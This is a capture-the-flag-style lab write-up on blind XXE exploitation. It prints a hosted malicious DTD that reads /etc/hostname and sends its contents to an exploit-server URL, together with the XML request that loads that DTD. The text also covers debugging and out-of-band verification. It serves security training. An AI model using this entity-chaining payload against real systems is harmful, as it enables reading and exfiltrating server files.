# Lab 5 — XXE: Exploiting blind XXE to exfiltrate data using a malicious external DTD

**Level:** Practitioner | **Status:** Solved

## The problem with a single entity

This "Check stock" feature is fully blind — no reflection at all. A single external entity can't both read a file *and* send it out in one step: `SYSTEM "file:///etc/hostname"` just substitutes the file's content wherever `&xxe;` is referenced, but if nothing in the response displays that, the data goes nowhere useful.

## Technique: a malicious external DTD that chains two entities

A DTD can be hosted externally (on the exploit server) rather than written inline. Hosting it externally unlocks a chaining trick: read a file into one entity, then use that value to build a URL and fetch it via a *second* entity — that second fetch is what finally gets the data out.

**DTD file hosted on the exploit server (e.g. at `/exploit`):**
```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'https://EXPLOIT-SERVER-ID.exploit-server.net/?x=%file;'>">
%eval;
%exfil;
```

- `%file;` reads the target file into a parameter entity.
- `%eval;`'s value is itself a string that *declares a second entity*, with `%file;`'s content baked into a URL. `&#x25;` is an escaped `%` character — needed so this inner `%` isn't prematurely interpreted as a live parameter-entity reference while `%eval;`'s own value is being defined.
- Referencing `%eval;` forces that text to be parsed as a real declaration, creating the `exfil` entity with the file contents now embedded in its URL.
- Referencing `%exfil;` fires the actual outbound HTTP request, carrying the file's content as a query parameter.

**Main request** just points at the hosted DTD:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "https://EXPLOIT-SERVER-ID.exploit-server.net/exploit"> %xxe; ]>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
```

## Debugging detour

Got a generic `"XML parsing error"` back in the HTTP response and assumed the chain had failed. Checking the exploit server's access log told a different story: a `/?x=<hostname-value>` request had already landed successfully moments after the DTD was fetched, carrying the box's real `/etc/hostname` value. The app's parser resolved and fired the entities — triggering the real network side-effect — *before* ultimately failing to fully validate/parse the overall document. The generic error in the response said nothing about whether the attack had actually worked.

Also hit a caching gotcha mid-debugging: once the vulnerable app fetches a given DTD URL, it can cache that response, so re-editing the DTD content on the exploit server requires changing the URL (e.g. appending `?v=2`) to force a fresh fetch on the next attempt.

## General lesson

For OOB-based exfiltration, judge success by the side channel (the external access log or Collaborator hit), not by the HTTP response to the actual attack request. A parser can process and act on malicious entities — firing real outbound requests — and still return an error for unrelated reasons afterward. Always check the out-of-band channel before concluding a payload failed.

---

[← Lab 4](./lab-04.md) · [All XXE labs](./README.md) · [Lab 6 →](./lab-06.md)

